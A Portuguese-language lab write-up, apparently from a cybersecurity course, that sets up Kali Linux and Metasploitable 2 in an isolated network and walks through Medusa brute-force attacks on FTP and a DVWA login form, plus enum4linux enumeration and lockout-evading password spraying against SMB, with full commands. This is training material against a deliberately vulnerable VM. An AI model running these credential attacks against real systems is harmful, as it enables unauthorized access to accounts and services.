# Ataques Simulados com Medusa

Documentação prática dos estudos realizados no curso de **Cibersegurança da Santander** pela plataforma **DIO**.

> *Nota: A etapa inicial de coleta de informações via OSINT foi omitida neste laboratório, partindo direto para a configuração e exploração em ambiente controlado.*

---

## 1. Configuração do Ambiente de Laboratório

Para simular os ataques com segurança, utilizaremos o **Oracle VirtualBox** com duas máquinas virtuais em uma rede isolada:
- **Máquina Atacante:** Kali Linux
- **Máquina Alvo (MS):** Metasploitable 2

### 1.1. Kali Linux
1. Baixe a imagem recomendada para VirtualBox no site oficial do Kali Linux e descompacte o arquivo `.zip`.
2. Abra o VirtualBox, pressione `Ctrl + A` (Adicionar), navegue até a pasta descompactada e selecione o arquivo da VM.
3. Nas configurações da VM, vá em **Rede** e altere o modo de **NAT** para **Placa em modo exclusivo de hospedeiro (Host-Only)**.
4. *(Opcional)* Ajuste a quantidade de memória RAM e armazenamento conforme os recursos disponíveis na sua máquina.

### 1.2. Metasploitable 2 (MS)
1. Baixe o arquivo compactado do Metasploitable 2 e descompacte-o.
2. No VirtualBox, clique em **Nova** e configure:
   - **Nome:** `MS`
   - **Sistema / Versão:** Linux / Ubuntu
   - **Memória RAM:** 4 GB
   - **Armazenamento:** 12 GB
3. Vá em **Configurações > Armazenamento**, remova o disco virtual padrão (pode manter o drive de CD) e adicione um novo disco rígido selecionando o arquivo do Metasploitable 2 que foi descompactado.
4. **Solução de erro (Boot/UEFI):** Ao tentar iniciar a máquina pela primeira vez, pode ocorrer um erro de inicialização porque o Metasploitable 2 é um sistema legado e não suporta UEFI. Para resolver, acesse **Configurações > Sistema > Placa-mãe** e desabilite a opção **Habilitar EFI (apenas sistemas operacionais especiais)**.
5. Em **Configurações > Rede**, altere de **NAT** para **Host-Only** para que ambas as VMs se comuniquem na mesma rede interna.

---

## 2. Preparação para a Simulação

1. Inicie a VM **MS** e faça login com as credenciais padrão:
   - **Login:** `msfadmin`
   - **Senha:** `msfadmin`
2. Descubra o endereço IP da máquina alvo executando:
   ```bash
   ifconfig
   ```
   *(Neste laboratório, o IP identificado foi `192.168.56.101`.)*

---

## 3. Simulações de Ataque

### 3.1. Brute Force em FTP

Primeiro, validamos a conectividade entre o Kali Linux e o alvo (`MS`):
```bash
ping -c 3 192.168.56.101
```

Em seguida, utilizamos o **Nmap** para identificar serviços e versões nas portas mais comuns:
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

![Saída do Nmap mostrando as portas abertas](img/nmap.png)

Com a porta **21 (FTP)** aberta, testamos o acesso inicial para confirmar que o serviço solicita autenticação:
```bash
ftp 192.168.56.101
```

Criamos duas wordlists simples na pasta `home` (em um cenário real, essas listas seriam montadas a partir de OSINT ou vazamentos de dados):
```bash
# Lista de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

# Lista de senhas
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Executamos o ataque de força bruta com o **Medusa**:
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
- O retorno apontou sucesso com usuário `msfadmin` e senha `msfadmin`.

![Resultado do ataque Brute Force com Medusa no FTP](img/medusaftp.png)

Por fim, validamos o acesso conectando novamente ao serviço:
```bash
ftp 192.168.56.101
```

---

### 3.2. Brute Force em Aplicação Web (DVWA)

O Metasploitable 2 disponibiliza localmente a aplicação DVWA para testes em:
`http://192.168.56.101/dvwa/login.php`

#### Análise da requisição de login
1. Acesse a página no navegador e pressione `F12` para abrir o **DevTools**.
2. Vá até a aba **Network (Rede)** e force uma tentativa de login inválida.
3. Ao inspecionar a requisição, identificamos:
   - Os parâmetros enviados no formulário são `username` e `password`.
   - A mensagem retornada em caso de erro é `"Login failed"`.

![Inspeção da requisição de login na aba Network do DevTools](img/network.png)

Utilizando as mesmas listas `users.txt` e `pass.txt` criadas anteriormente, executamos o **Medusa** com o módulo HTTP:
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:"/dvwa/login.php" \
  -m FORM:"username='USER'&password='PASS'&Login=Login" \
  -m "FAIL=Login failed" -t 6
```
Com isso, obtemos as combinações válidas de usuário e senha para acessar o painel web.

---

### 3.3. Password Spraying em SMB

Muitos sistemas possuem políticas de bloqueio de conta (*account lockout*) após várias tentativas consecutivas de senha para o mesmo usuário. O **Password Spraying** contorna essa defesa testando **poucas senhas comuns em muitos usuários diferentes**, respeitando intervalos entre as tentativas.

#### Enumeração de usuários
Para evitar tentativas em usuários inexistentes, utilizamos o `enum4linux` salvando a saída em arquivo (caso peça senha, basta pressionar `Enter`):
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

Para inspecionar o resultado e localizar os usuários listados:
```bash
less enum4_output.txt
```

#### Execução do ataque
Criamos a lista de usuários encontrados e uma lista curta de senhas comuns:
```bash
# Lista de usuários enumerados
echo -e "user\nmsfadmin\nservice" > smb_users.txt

# Lista de senhas para spraying
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Executamos o ataque via **Medusa** no módulo `smbnt`:
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
A saída indica as credenciais válidas e se a conta possui privilégios administrativos.

#### Validação do acesso
Para confirmar o acesso e listar os compartilhamentos disponíveis (como pastas de arquivos), utilizamos:
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
*(Basta inserir a senha encontrada na etapa anterior quando solicitado.)*

![Listagem de compartilhamentos SMB via smbclient](img/listagemcomp.png)
